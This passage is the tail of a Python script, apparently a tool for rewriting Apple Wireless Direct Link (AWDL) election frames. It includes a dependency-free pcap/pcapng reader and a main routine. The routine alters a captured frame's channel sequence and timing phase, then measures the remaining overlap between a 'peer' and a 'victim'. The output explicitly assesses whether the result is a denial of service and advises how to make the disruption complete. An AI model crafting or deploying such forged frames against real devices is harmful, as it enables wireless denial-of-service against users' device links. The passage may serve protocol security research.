    for i, x, y in changed:
        print(f"  +{i:<5d} {x:02x} -> {y:02x}", file=out)


# ---------------------------------------------------------------------------
# Minimal capture reader, so this runs with no dependencies and no radio
# ---------------------------------------------------------------------------

def read_capture(path: str, limit: int = 0) -> list[bytes]:
    """Read raw link-layer frames from a classic pcap or a pcapng.

    path   the capture file.
    limit  stop after this many frames, or 0 for all of them.

    Returns a list of raw frames, radiotap header included. Raises FrameError if
    the file is neither format, and OSError if it cannot be read.

    Included so this file has no third-party dependencies and can be exercised
    offline with no radio present. Classic pcap has a 24-byte file header and
    16-byte record headers; pcapng frames live in Enhanced Packet Blocks, block
    type 6, whose captured length is at block offset 20 and whose data begins at
    offset 28.
    """
    with open(path, "rb") as fh:
        data = fh.read()
    frames: list[bytes] = []

    if data[:4] in (b"\xd4\xc3\xb2\xa1", b"\xa1\xb2\xc3\xd4"):        # classic pcap
        endian = "<" if data[:4] == b"\xd4\xc3\xb2\xa1" else ">"
        p = 24
        while p + 16 <= len(data):
            _, _, caplen, _ = struct.unpack_from(endian + "IIII", data, p)
            p += 16
            frames.append(data[p:p + caplen])
            p += caplen
            if limit and len(frames) >= limit:
                break
        return frames

    if data[:4] != b"\x0a\x0d\x0d\x0a":
        raise FrameError("not a pcap or pcapng file")

    p = 0                                                             # pcapng
    endian = "<"
    while p + 12 <= len(data):
        btype, = struct.unpack_from(endian + "I", data, p)
        if btype == 0x0A0D0D0A:
            magic, = struct.unpack_from("<I", data, p + 8)
            endian = "<" if magic == 0x1A2B3C4D else ">"
        blen, = struct.unpack_from(endian + "I", data, p + 4)
        if blen < 12 or p + blen > len(data):
            break
        if btype == 6:                                                # Enhanced Packet Block
            caplen, = struct.unpack_from(endian + "I", data, p + 20)
            frames.append(data[p + 28:p + 28 + caplen])
            if limit and len(frames) >= limit:
                break
        p += blen
    return frames


def _first_awdl_action(frames: Sequence[bytes]) -> bytes:
    """The first frame carrying both a synchronisation element and an election record.

    frames  everything read out of the capture.

    Returns the frame. Raises FrameError when no frame carries both element 4
    and element 24: element 4 is what holds the schedule to rewrite, and element
    24 is what makes the frame an election frame worth rewriting.
    """
    for f in frames:
        try:
            tlvs = {t for t, _, _ in iter_tlvs(f)}
        except (FrameError, struct.error):
            continue
        if AWDL_SYNC_PARAMS_TLV in tlvs and AWDL_ELECTION_PARAMS_V2_TLV in tlvs:
            return f
    raise FrameError("no AWDL frame carrying both TLV 4 and TLV 24 in this capture")


def main(argv: list[str]) -> int:
    """Run the whole offline analysis against one capture file.

    argv  sys.argv. argv[1] is the capture, argv[2] the target channel
          (default 6), argv[3] the phase shift in slots (default 0).

    Returns 0, or 2 with the usage line when no capture is given. Prints the
    original frame, the rewritten frame, the byte diff, a partial-overlap
    control keeping the two social slots, the overlap left by every phase shift
    from 1 to 15, the phase-only arm, and the residual path left by the channel
    arm alone.
    """
    if len(argv) < 2:
        print(__doc__)
        print("usage: awdl_chanseq_rewrite.py <capture.pcap[ng]> [target_channel] [phase_shift_slots]")
        return 2

    path = argv[1]
    channel = int(argv[2]) if len(argv) > 2 else 6
    shift = int(argv[3]) if len(argv) > 3 else 0

    frames = read_capture(path)
    original = _first_awdl_action(frames)
    print(f"read {len(frames)} frames from {path}\n")

    verify(original, "ORIGINAL (as captured)")
    print()

    moved = rewrite_channel_sequence(original, channel, aw_counter_shift_slots=shift)
    verify(moved, f"REWRITTEN to channel {channel}, phase +{shift} slots")
    print()
    diff(original, moved)

    print("\n--- partial overlap control: social slots 0 and 10 left in place ---")
    partial = rewrite_channel_sequence(original, channel, keep_slots=(0, 10))
    verify(partial, f"REWRITTEN to channel {channel}, slots 0 and 10 preserved")

    # Which shift actually separates the two devices?  Measure it; do not assume
    # that half of sixteen slots is the answer.  Real sequences are sparse, so
    # the best shift is usually much smaller.
    baseline = decode_chanseq(original, find_tlv(original, AWDL_CHAN_SEQ_TLV)[0]).channels()
    k, ov = best_phase_shift(baseline)
    print("\n--- residual-path analysis ---")
    print(f"peer schedule: {baseline}")
    for cand in range(1, AWDL_CHANSEQ_LENGTH):
        o = overlap(baseline, baseline, cand)
        mark = "  <== best" if cand == k else ""
        print(f"  shift {cand:2d} slots (aw_counter +{4 * cand:2d}): "
              f"{len(o)} overlapping slot(s) {o}{mark}")

    print(f"\n--- phase-only arm: channel list untouched, shift {k} ---")
    phase = shift_aw_phase_only(original, k)
    verify(phase, f"PHASE SHIFTED by {k} slots, no channel edit")
    print()
    diff(original, phase)

    print("\n--- residual path left by the CHANNEL arm ---")
    moved_ch = decode_chanseq(moved, find_tlv(moved, AWDL_CHAN_SEQ_TLV)[0]).channels()
    ov_ch = overlap(baseline, moved_ch, 0)
    print(f"peer   {baseline}")
    print(f"victim {moved_ch}")
    print(f"still on the same channel in slot(s): {ov_ch}")
    if ov_ch:
        print(f"  => NOT a denial of service: a working link survives at "
              f"{len(ov_ch)}/{AWDL_CHANSEQ_LENGTH} duty cycle. Combine with the "
              f"phase shift, or pick a channel the peer never visits.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
